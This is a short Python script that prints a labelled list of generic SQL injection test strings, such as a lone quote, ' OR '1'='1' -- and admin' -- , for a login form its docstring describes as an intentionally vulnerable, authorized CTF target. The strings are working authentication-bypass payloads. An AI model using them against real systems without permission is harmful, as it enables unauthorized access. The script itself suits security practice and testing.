#!/usr/bin/env python3
"""
Print generic SQL injection test strings for an intentionally vulnerable
local/authorized CTF login form. These are candidate probes, not verified
payloads for any particular remote target.
"""
CASES = [
    ("single-quote error probe", "'"),
    ("boolean condition, quoted input", "' OR '1'='1' -- "),
    ("boolean condition, numeric input", " OR 1=1 -- "),
    ("comment after username", "admin' -- "),
    ("parenthesis variant", "') OR ('1'='1' -- "),
]

if __name__ == "__main__":
    for label, payload in CASES:
        print(f"[{label}]\n{payload}\n")
